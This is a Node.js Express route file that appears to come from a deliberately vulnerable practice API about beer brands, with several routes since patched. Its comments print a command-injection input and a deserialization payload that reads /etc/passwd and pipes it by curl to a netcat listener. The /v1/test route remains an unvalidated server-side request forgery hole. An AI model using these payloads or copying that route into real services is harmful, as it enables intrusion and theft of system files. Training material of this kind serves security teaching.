'use strict';

// Add HTML escaping function
const escapeHtml = (unsafe) => {
    if (typeof unsafe !== 'string') return String(unsafe);
    return unsafe
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
};

module.exports = (app, db) => {

    //Get System/ warehouse information
    /**
     * GET /v1/status/{brand}
     * @summary Check if brand website is available through curl (RCE - Remote Code Execution)
     * @description command execution - brand="bud | whoami"
     * @tags system
     * @param {string} brand.path.required - the beer brand you want to test
     */
    app.get('/v1/status/:brand', (req, res) => {
        const axios = require('axios');
        const brand = encodeURIComponent(req.params.brand);
        const url = `https://letmegooglethat.com/?q=${brand}`;
        
        axios.get(url, { 
            timeout: 5000,
            headers: {
                'User-Agent': 'Mozilla/5.0 (Security Test)'
            }
        })
        .then(response => {
            // Escape HTML to prevent XSS
            const safeOutput = escapeHtml(response.data);
            res.send(safeOutput);
        })
        .catch(error => {
            console.error('Error:', error);
            res.status(500).send('Error occurred while checking status');
        });
    });

    //redirect user to brand
    /**
     * GET /v1/redirect/
     * @summary Redirect the user the beer brand website (Insecure redirect)
     * @Author 
     * @tags system
     * @param {string} url.query.required - the beer brand you want to redirect to
     */
    app.get('/v1/redirect/', (req, res, next) => {
    const url = req.query.url;
    
    if (!url) {
        return res.status(400).json({ error: 'URL parameter is required' });
    }
    
    try {
        // Parse the URL to validate it
        const parsedUrl = new URL(url);
        
        // Whitelist allowed domains (adjust as needed)
        const allowedDomains = [
            'example.com',
            'beercompany.com',
            'trustedsite.com'
        ];
        
        // Get the hostname (domain)
        const hostname = parsedUrl.hostname;
        
        // Check if domain is in whitelist
        const isAllowed = allowedDomains.some(domain => 
            hostname === domain || hostname.endsWith('.' + domain)
        );
        
        if (!isAllowed) {
            return res.status(400).json({ 
                error: 'Redirect to this domain is not allowed',
                allowedDomains: allowedDomains
            });
        }
        
        // Only allow HTTP and HTTPS protocols
        if (parsedUrl.protocol !== 'http:' && parsedUrl.protocol !== 'https:') {
            return res.status(400).json({ 
                error: 'Only HTTP and HTTPS protocols are allowed' 
            });
        }
        
        console.log('Safe redirect to:', url);
        res.redirect(url);
        
    } catch (error) {
        // If URL parsing fails, it's an invalid URL
        return res.status(400).json({ 
            error: 'Invalid URL format',
            details: 'Please provide a valid URL including protocol (http:// or https://)'
        });
    }
    });

    //initialize list of beers
    /**
     * POST /v1/init/
     * @summary Initalize beers from object (Insecure Object Deserialization)
     * @description 
            {"rce":"_$$ND_FUNC$$_function ()
            {require('child_process').exec(
            '/bin/sh -c \"cat /etc/passwd | tr \'\n\' \' \' | curl -d @- localhost:4444\"',
            function(error, stdout, stderr)
            {console.log(stdout) }
            );} () "}


            netcat -l 4444
     * @Author Insecure Object Deserialization
     * @tags system
     * @param {object} request.body.required - the beer brand you want to test
     */
    app.post('/v1/init', (req, res) => {
    try {
        // 1. Check if body exists
        if (!req.body || typeof req.body !== 'object') {
            return res.status(400).json({ 
                error: 'Request body must be a JSON object' 
            });
        }

        // 2. Use safe JSON parsing instead of node-serialize
        // The 'object' field should contain JSON string
        const body = req.body.object;
        
        if (typeof body !== 'string') {
            return res.status(400).json({ 
                error: 'The "object" field must be a JSON string' 
            });
        }

        // 3. Parse JSON safely (NOT node-serialize)
        const parsedData = JSON.parse(body);
        
        // 4. Validate the structure
        if (!parsedData || typeof parsedData !== 'object') {
            return res.status(400).json({ 
                error: 'Invalid data format: expected an object' 
            });
        }

        // 5. Validate expected beer properties (if any)
        // This depends on what your app expects
        const allowedProperties = ['name', 'brewery', 'style', 'abv', 'ibu', 'color', 'description'];
        const validatedData = {};
        
        // Only include allowed properties
        for (const prop of allowedProperties) {
            if (parsedData[prop] !== undefined) {
                validatedData[prop] = parsedData[prop];
            }
        }

        // 6. Process the data (example - you might want to save to database)
        // For now, just log and return success
        console.log('Received valid beer data:', Object.keys(validatedData));
        
        // Example: Save to database (uncomment if needed)
        // await db.beer.create(validatedData);
        
        // 7. Return success response
        res.status(200).json({
            success: true,
            message: 'Beer data processed successfully',
            data: validatedData,
            note: 'Data was validated and sanitized before processing'
        });
        
    } catch (error) {
        console.error('Initialization error:', error);
        
        // Handle specific error types
        if (error instanceof SyntaxError) {
            return res.status(400).json({ 
                error: 'Invalid JSON format in the "object" field' 
            });
        }
        
        if (error instanceof TypeError) {
            return res.status(400).json({ 
                error: 'Invalid data type in the request' 
            });
        }
        
        // Generic error for unexpected issues
        res.status(500).json({ 
            error: 'Internal server error during initialization',
            details: process.env.NODE_ENV === 'development' ? error.message : undefined
        });
    }
    });

    //perform a test on an endpoint
    /**
     * GET /v1/test/
     * @summary Perform a get request on another url in the system (SSRF - Server Side Request Forgery)
     * @tags system
     * @param {string} url.query.required - the beer brand you want to redirect to
     */
    app.get('/v1/test/', (req, res) => {
        var requests = require('axios');
        var url = req.query.url;
        console.log(url);
        if (url) {
            requests.get(url)
                .then(Ares => {
                    //console.log(Ares);
                    res.json({ response: Ares.status });
                    console.log(`statusCode: ${Ares.status}`);
                })
                .catch(error => {
                    console.error(error);
                    res.json({ response: error });
                });
        } else {
            res.json({ error: "No url provided" });
        }
    });
};